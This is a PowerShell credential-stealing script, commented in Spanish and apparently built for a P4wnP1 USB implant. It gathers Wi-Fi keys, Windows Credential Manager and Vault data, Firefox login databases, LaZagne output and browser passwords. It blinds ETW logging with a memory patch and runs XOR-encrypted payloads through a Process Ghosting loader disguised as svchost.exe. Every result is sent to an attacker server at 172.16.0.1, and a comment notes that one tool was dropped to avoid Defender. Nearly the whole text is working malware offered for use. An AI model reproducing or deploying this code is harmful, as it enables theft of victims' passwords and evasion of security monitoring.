# dropbox.ps1 - Exfiltracion automatica P4wnP1 (6 vectores)
# Pi: upload server 8080, file server 8081 en 172.16.0.1
# Ficheros con prefijo hostname; resumen unificado acumulativo

$hn = $env:COMPUTERNAME
$ts = Get-Date -Format "yyyy-MM-dd HH:mm"
$piUp   = "http://172.16.0.1:8080"
$piDown = "http://172.16.0.1:8081"

# Diagnostico: subir hostname para verificar
$diagBytes = [System.Text.Encoding]::UTF8.GetBytes("hostname=$hn ts=$ts")
Invoke-WebRequest -Uri $piUp -Method POST -Headers @{'X-Filename'="DIAG_${hn}.txt"} -Body $diagBytes -UseBasicParsing | Out-Null

function Send-Data($fname, $data) {
    if ($data -and $data.Length -gt 0) {
        Invoke-WebRequest -Uri "http://172.16.0.1:8080" -Method POST -Headers @{'X-Filename'=$fname} -Body $data -UseBasicParsing | Out-Null
    }
}
function Send-File($fname, $fpath) {
    if ((Test-Path $fpath) -and (Get-Item $fpath).Length -gt 0) {
        Invoke-WebRequest -Uri "http://172.16.0.1:8080" -Method POST -Headers @{'X-Filename'=$fname} -InFile $fpath -UseBasicParsing
    }
}

$resumen = ""

# =================================================================
# Vector 1: WiFi
# =================================================================
$wifiRaw = ''
$wifiResumen = ''
$perfiles = netsh wlan show profiles | Select-String ': (.+)$' | ForEach-Object { $_.Matches.Groups[1].Value.Trim() }
foreach($p in $perfiles){
    $detail = netsh wlan show profile name="$p" key=clear | Out-String
    $wifiRaw += "`r`n=== $p ===`r`n$detail"
    $keyMatch = [regex]::Match($detail, '(?:Contenido de la clave|Key Content)\s*:\s*(.+)')
    if ($keyMatch.Success) {
        $wifiResumen += "  $p : $($keyMatch.Groups[1].Value.Trim())`r`n"
    } else {
        $wifiResumen += "  $p : (sin clave o abierta)`r`n"
    }
}
$wifiRaw | Out-File $env:TEMP\w.txt -Encoding utf8
Send-File "${hn}_wifi.txt" $env:TEMP\w.txt
Remove-Item $env:TEMP\w.txt -Force -ErrorAction SilentlyContinue
$resumen += "--- WiFi ($(@($perfiles).Count) redes) ---`r`n$wifiResumen`r`n"

# =================================================================
# Vector 2: Credential Manager + Vault
# =================================================================
$credRaw = cmdkey /list | Out-String
$credRaw | Out-File $env:TEMP\cr.txt -Encoding utf8
Send-File "${hn}_creds.txt" $env:TEMP\cr.txt
Remove-Item $env:TEMP\cr.txt -Force -ErrorAction SilentlyContinue

$vaultCount = 0
$vaultDir = "$env:LOCALAPPDATA\Microsoft\Vault"
foreach($f in (Get-ChildItem $vaultDir -Recurse -File -ErrorAction SilentlyContinue)){
    Send-File "${hn}_vault_$($f.Name)" $f.FullName
    $vaultCount++
}
$resumen += "--- Credman + Vault ---`r`n$credRaw`r`n  Vault: $vaultCount ficheros exfiltrados`r`n`r`n"

# =================================================================
# Vector 3: Firefox blobs
# =================================================================
$prof = Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Directory -Filter "*default-release*" -ErrorAction SilentlyContinue | Select-Object -First 1
$ffResumen = ""
if($prof){
    foreach($f in @('logins.json','key4.db','cert9.db')){
        $fpath = Join-Path $prof.FullName $f
        if(Test-Path $fpath){ Send-File "${hn}_ff_$f" $fpath }
    }
    $ffResumen = "  Perfil: $($prof.Name) (logins.json + key4.db + cert9.db)`r`n"
} else {
    $ffResumen = "  No se encontro perfil Firefox`r`n"
}

# Vector 4 eliminado: firefox_decrypt (ffd.py) detectado por Defender como PUA.
# Firefox ahora cubierto por LaZagne (Vector 5) y por la exfiltración directa
# de logins.json + key4.db (Vector 3 arriba).
$resumen += "--- Firefox ---`r`n$ffResumen`r`n"

# =================================================================
# Ghost loader compartido (ETW bypass + Process Ghosting)
# =================================================================
$etwSrc = @'
using System;using System.Runtime.InteropServices;
public class EtwP{
[DllImport("kernel32")]public static extern IntPtr GetProcAddress(IntPtr m,string p);
[DllImport("kernel32")]public static extern IntPtr LoadLibrary(string l);
[DllImport("kernel32")]public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);
public static void P(){IntPtr h=LoadLibrary("ntdll.dll");IntPtr a=GetProcAddress(h,"EtwEventWrite");
if(a!=IntPtr.Zero){uint o;VirtualProtect(a,(UIntPtr)1,0x40,out o);
Marshal.WriteByte(a,0xC3);VirtualProtect(a,(UIntPtr)1,o,out o);}}}
'@
try{Add-Type -TypeDefinition $etwSrc}catch{}
[EtwP]::P()

$ghostSrc = @'
using System;using System.IO;using System.Runtime.InteropServices;
public class GhL{
const uint GRW=0xC0010000;const uint SA=0xF001F;const uint PA=0x001F0FFF;
const uint TA=0x001FFFFF;const uint MC=0x1000;const uint MR=0x2000;
const uint PW=0x04;const uint PR=0x02;const uint SI=0x1000000;
[StructLayout(LayoutKind.Sequential)]struct ISB{public IntPtr S;public IntPtr I;}
[StructLayout(LayoutKind.Sequential)]struct FDI{[MarshalAs(UnmanagedType.U1)]public bool D;}
[StructLayout(LayoutKind.Sequential)]struct US{public ushort L;public ushort M;public IntPtr B;}
[StructLayout(LayoutKind.Sequential)]struct PBI{
    public IntPtr E;public IntPtr P;public IntPtr A;public IntPtr B;public IntPtr U;public IntPtr I;}
[DllImport("kernel32.dll",SetLastError=true,CharSet=CharSet.Unicode)]
static extern IntPtr CreateFileW(string p,uint a,uint s,IntPtr x,uint d,uint f,IntPtr t);
[DllImport("kernel32.dll",SetLastError=true)]
static extern bool WriteFile(IntPtr h,byte[] b,uint l,out uint w,IntPtr o);
[DllImport("kernel32.dll")]static extern IntPtr GetCurrentProcess();
[DllImport("kernel32.dll",SetLastError=true)]
static extern bool ReadProcessMemory(IntPtr p,IntPtr a,byte[] b,int s,out int r);
[DllImport("kernel32.dll",SetLastError=true)]
static extern bool WriteProcessMemory(IntPtr p,IntPtr a,byte[] b,int s,out int w);
[DllImport("kernel32.dll")]static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]static extern bool GetExitCodeProcess(IntPtr h,out uint c);
[DllImport("kernel32.dll")]static extern bool CloseHandle(IntPtr h);
[DllImport("ntdll.dll")]
static extern uint NtCreateSection(out IntPtr h,uint a,IntPtr o,IntPtr m,uint p,uint t,IntPtr f);
[DllImport("ntdll.dll")]
static extern uint NtSetInformationFile(IntPtr h,out ISB i,ref FDI d,uint l,int c);
[DllImport("ntdll.dll")]static extern uint NtClose(IntPtr h);
[DllImport("ntdll.dll")]
static extern uint NtCreateProcessEx(out IntPtr h,uint a,IntPtr o,IntPtr p,uint f,IntPtr s,IntPtr d,IntPtr e,uint j);
[DllImport("ntdll.dll")]
static extern uint NtQueryInformationProcess(IntPtr p,int c,ref PBI i,int l,out int r);
[DllImport("ntdll.dll")]
static extern uint NtAllocateVirtualMemory(IntPtr p,ref IntPtr a,IntPtr z,ref IntPtr s,uint t,uint pr);
[DllImport("ntdll.dll")]
static extern uint NtWriteVirtualMemory(IntPtr p,IntPtr a,byte[] b,uint s,out uint w);
[DllImport("ntdll.dll")]
static extern uint NtCreateThreadEx(out IntPtr h,uint a,IntPtr o,IntPtr p,IntPtr s,IntPtr pa,uint f,IntPtr z,IntPtr ss,IntPtr ms,IntPtr at);
[DllImport("ntdll.dll",CharSet=CharSet.Unicode)]
static extern uint RtlCreateProcessParametersEx(out IntPtr p,ref US i,IntPtr d,ref US c,ref US cl,IntPtr e,IntPtr w,IntPtr di,IntPtr si,IntPtr r,uint f);
[DllImport("ntdll.dll")]
static extern void RtlInitUnicodeString(ref US d,[MarshalAs(UnmanagedType.LPWStr)]string s);
[DllImport("ntdll.dll")]static extern uint RtlDestroyProcessParameters(IntPtr p);
static IntPtr BAD=new IntPtr(-1);
public static uint Run(byte[] pe,string img,string cmd,string wd){
    string tmp=Path.Combine(Path.GetTempPath(),"g_"+new Random().Next(10000,99999)+".tmp");
    IntPtr hF=BAD,hS=IntPtr.Zero,hP=IntPtr.Zero,hT=IntPtr.Zero;
    try{
        hF=CreateFileW(tmp,GRW,3,IntPtr.Zero,2,0x80,IntPtr.Zero);
        if(hF==BAD)return 0xDEAD0001;
        var fd=new FDI{D=true};ISB io;
        uint st=NtSetInformationFile(hF,out io,ref fd,4,13);
        if(st!=0)return 0xDEAD0002;
        uint wr;WriteFile(hF,pe,(uint)pe.Length,out wr,IntPtr.Zero);
        st=NtCreateSection(out hS,SA,IntPtr.Zero,IntPtr.Zero,PR,SI,hF);
        if(st!=0)return 0xDEAD0003;
        NtClose(hF);hF=BAD;
        st=NtCreateProcessEx(out hP,PA,IntPtr.Zero,GetCurrentProcess(),0,hS,IntPtr.Zero,IntPtr.Zero,0);
        if(st!=0)return 0xDEAD0004;
        var pbi=new PBI();int rl;
        NtQueryInformationProcess(hP,0,ref pbi,Marshal.SizeOf(typeof(PBI)),out rl);
        byte[] b8=new byte[8];int rd;
        ReadProcessMemory(hP,IntPtr.Add(pbi.P,0x10),b8,8,out rd);
        long ib=BitConverter.ToInt64(b8,0);
        int elf=BitConverter.ToInt32(pe,0x3C);
        IntPtr ep=new IntPtr(ib+BitConverter.ToInt32(pe,elf+0x28));
        US ui=new US(),uc=new US(),ud=new US();
        RtlInitUnicodeString(ref ui,@"\??\"+img);
        RtlInitUnicodeString(ref uc,cmd);
        RtlInitUnicodeString(ref ud,wd.EndsWith("\\")?wd:wd+"\\");
        IntPtr pP;
        st=RtlCreateProcessParametersEx(out pP,ref ui,IntPtr.Zero,ref ud,ref uc,
            IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,0x01);
        if(st!=0)return 0xDEAD0005;
        int mx=Marshal.ReadInt32(pP,0);
        IntPtr rp=pP;IntPtr az=new IntPtr(mx);
        st=NtAllocateVirtualMemory(hP,ref rp,IntPtr.Zero,ref az,MC|MR,PW);
        if(st!=0){rp=IntPtr.Zero;az=new IntPtr(mx);
            st=NtAllocateVirtualMemory(hP,ref rp,IntPtr.Zero,ref az,MC|MR,PW);
            if(st!=0)return 0xDEAD0006;}
        byte[] pd=new byte[mx];Marshal.Copy(pP,pd,0,mx);
        if(rp.ToInt64()!=pP.ToInt64()){long d=rp.ToInt64()-pP.ToInt64();
            foreach(int o in new[]{0x40,0x58,0x68,0x78}){
                long pt=BitConverter.ToInt64(pd,o);
                if(pt>=pP.ToInt64()&&pt<pP.ToInt64()+mx)
                    Array.Copy(BitConverter.GetBytes(pt+d),0,pd,o,8);}
            long ev=BitConverter.ToInt64(pd,0x80);
            if(ev!=0&&ev>=pP.ToInt64()&&ev<pP.ToInt64()+mx)
                Array.Copy(BitConverter.GetBytes(ev+d),0,pd,0x80,8);}
        uint wt;NtWriteVirtualMemory(hP,rp,pd,(uint)mx,out wt);
        WriteProcessMemory(hP,IntPtr.Add(pbi.P,0x20),BitConverter.GetBytes(rp.ToInt64()),8,out rd);
        RtlDestroyProcessParameters(pP);
        st=NtCreateThreadEx(out hT,TA,IntPtr.Zero,hP,ep,IntPtr.Zero,0,
            IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero);
        if(st!=0)return 0xDEAD0007;
        WaitForSingleObject(hP,90000);
        uint ex;GetExitCodeProcess(hP,out ex);return ex;
    }catch{return 0xDEAD0008;}
    finally{if(hF!=BAD)NtClose(hF);if(hT!=IntPtr.Zero)CloseHandle(hT);
        if(hP!=IntPtr.Zero)CloseHandle(hP);if(hS!=IntPtr.Zero)NtClose(hS);
        try{File.Delete(tmp);}catch{}}}
}
'@
Add-Type -TypeDefinition $ghostSrc

function Invoke-GhostBin($binUrl, $xorKey, $patchSubsystem, $cmdLine, $workDir) {
    $tmpDir = Join-Path $env:TEMP "gh_$(Get-Random)"
    New-Item -ItemType Directory -Path $tmpDir -Force | Out-Null
    try {
        $binPath = Join-Path $tmpDir "b.bin"
        Invoke-WebRequest -Uri $binUrl -OutFile $binPath -UseBasicParsing
        $enc = [IO.File]::ReadAllBytes($binPath); Remove-Item $binPath -Force
        $dec = New-Object byte[] $enc.Length
        for($i=0;$i -lt $enc.Length;$i++){$dec[$i]=$enc[$i] -bxor $xorKey[$i%$xorKey.Length]}
        if ($patchSubsystem) {
            $elf = [BitConverter]::ToInt32($dec, 0x3C)
            $dec[$elf + 0x5C] = 2; $dec[$elf + 0x5D] = 0
        }
        $outDir = Join-Path $tmpDir "output"
        New-Item -ItemType Directory -Path $outDir -Force | Out-Null
        $cmd = $cmdLine -replace '\{OUT\}', $outDir
        $exitCode = [GhL]::Run($dec, "C:\Windows\System32\svchost.exe", $cmd, $tmpDir)
        $dec = $null; $enc = $null
        Start-Sleep -Seconds 3
        return @{ Exit = $exitCode; OutDir = $outDir; TmpDir = $tmpDir }
    } catch {
        return @{ Exit = 0xDEAD0000; Error = $_.Exception.Message; TmpDir = $tmpDir }
    }
}

# =================================================================
# Vector 5: LaZagne (credential dumping - exe descifrado a disco)
# PyInstaller no soporta ghosting (necesita auto-extraerse)
# =================================================================
$lzResumen = ""
$xk = [byte[]]@(0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53)
$lzTmp = $null
try {
    $lzTmp = Join-Path $env:TEMP "sv_$(Get-Random)"
    New-Item -ItemType Directory -Path $lzTmp -Force | Out-Null
    $lzOut = Join-Path $lzTmp "output"
    New-Item -ItemType Directory -Path $lzOut -Force | Out-Null
    $binPath = Join-Path $lzTmp "b.bin"
    Invoke-WebRequest -Uri "$piDown/svcdata.bin" -OutFile $binPath -UseBasicParsing
    $enc = [IO.File]::ReadAllBytes($binPath); Remove-Item $binPath -Force
    $dec = New-Object byte[] $enc.Length
    for($i=0;$i -lt $enc.Length;$i++){$dec[$i]=$enc[$i] -bxor $xk[$i%$xk.Length]}
    $exePath = Join-Path $lzTmp "svcdata.exe"
    [IO.File]::WriteAllBytes($exePath, $dec); $dec=$null; $enc=$null
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $exePath
    $psi.Arguments = "all -oJ -output `"$lzOut`""
    $psi.WorkingDirectory = $lzTmp
    $psi.UseShellExecute = $false; $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true; $psi.CreateNoWindow = $true
    $proc = [System.Diagnostics.Process]::Start($psi)
    $null = $proc.StandardOutput.ReadToEnd()
    $null = $proc.StandardError.ReadToEnd()
    $proc.WaitForExit(90000)
    Remove-Item $exePath -Force -ErrorAction SilentlyContinue
    $jsons = @()
    if (Test-Path $lzOut) {
        $jsons = Get-ChildItem -Path $lzOut -Filter "*.json" -Recurse -ErrorAction SilentlyContinue
    }
    foreach ($json in $jsons) {
        $content = [IO.File]::ReadAllBytes($json.FullName)
        if ($content.Length -gt 0) {
            Send-Data "${hn}_lz_$($json.Name)" $content
            try {
                $lzResumen += (Get-Content $json.FullName -Raw) + "`r`n"
            } catch {}
        }
    }
    if ($jsons.Count -eq 0) {
        $lzResumen = "  Sin datos (exit=$($proc.ExitCode))`r`n"
        Send-Data "${hn}_lz_skip.txt" ([Text.Encoding]::UTF8.GetBytes("exit=$($proc.ExitCode)"))
    }
} catch {
    $lzResumen = "  Error: $($_.Exception.Message)`r`n"
} finally {
    if ($lzTmp -and (Test-Path $lzTmp)) { Remove-Item -Recurse -Force $lzTmp }
}
$resumen += "--- LaZagne ---`r`n$lzResumen`r`n"

# =================================================================
# Vector 6: Browser config (ABE bypass) - via ghost loader
# =================================================================
$ceResumen = ""
$ceParsed = ""
try {
    $gh = Invoke-GhostBin -binUrl "$piDown/bcopts.bin" -xorKey $xk -patchSubsystem $true `
        -cmdLine "svchost.exe --kill --output-path `"{OUT}`" all" -workDir $env:TEMP
    $jsons = @()
    if (Test-Path $gh.OutDir) {
        $jsons = Get-ChildItem -Path $gh.OutDir -Filter "*.json" -Recurse -ErrorAction SilentlyContinue
    }
    foreach ($json in $jsons) {
        $content = [IO.File]::ReadAllBytes($json.FullName)
        if ($content.Length -gt 0) {
            $rel = $json.FullName.Replace("$($gh.OutDir)\", "")
            $parts = $rel -split "\\"
            if ($parts.Count -ge 3) {
                $ceFname = "${hn}_ce_$($parts[0])_$($parts[1])_$($parts[2])"
            } else {
                $ceFname = "${hn}_ce_$($json.Name)"
            }
            Send-Data $ceFname $content
            if ($json.Name -eq "passwords.json") {
                try {
                    $pwds = (Get-Content $json.FullName -Raw) | ConvertFrom-Json
                    foreach ($p in $pwds) {
                        $line = "  {0} ; {1} ; {2} ; {3}" -f $parts[0], $p.url, $p.user, $p.pass
                        $ceResumen += "$line`r`n"
                        $ceParsed += "$line`r`n"
                    }
                } catch {}
            }
        }
    }
    if ($jsons.Count -eq 0) {
        $ceResumen = "  Sin datos (exit=0x$($gh.Exit.ToString('X8')))`r`n"
        Send-Data "${hn}_ce_skip.txt" ([Text.Encoding]::UTF8.GetBytes("Ghost exit=0x$($gh.Exit.ToString('X8'))"))
    }
} catch {
    $ceResumen = "  Error: $($_.Exception.Message)`r`n"
} finally {
    if ($gh -and $gh.TmpDir -and (Test-Path $gh.TmpDir)) { Remove-Item -Recurse -Force $gh.TmpDir }
}
$resumen += "--- Navegadores (ChromElevator) ---`r`n$ceResumen`r`n"

# =================================================================
# Resumen unificado con deteccion de cambios
# =================================================================
$fingerprint = [string]$wifiResumen + [string]$credRaw + [string]$ffResumen + [string]$ceParsed
if (-not $fingerprint) { $fingerprint = [string]$resumen }
$hashBytes = [System.Security.Cryptography.SHA256]::Create().ComputeHash(
    [System.Text.Encoding]::UTF8.GetBytes($fingerprint))
$hash = [System.BitConverter]::ToString($hashBytes).Replace("-","").Substring(0,16)

$seccion = "======== $hn - $ts [$hash] ========`r`n`r`n$resumen"

$existing = ""
try {
    $existing = (Invoke-WebRequest -Uri "$piDown/${hn}_resumen.txt" -UseBasicParsing).Content
} catch {}

$yaExiste = $false
if ($existing -match "\[$hash\]") {
    $yaExiste = $true
}

if (-not $yaExiste) {
    $combined = "$existing`r`n$seccion"
    Send-Data "${hn}_resumen.txt" ([System.Text.Encoding]::UTF8.GetBytes($combined))
} else {
    Send-Data "${hn}_resumen_nochange.txt" ([System.Text.Encoding]::UTF8.GetBytes("$hn - $ts - sin cambios respecto a la ultima pasada"))
}
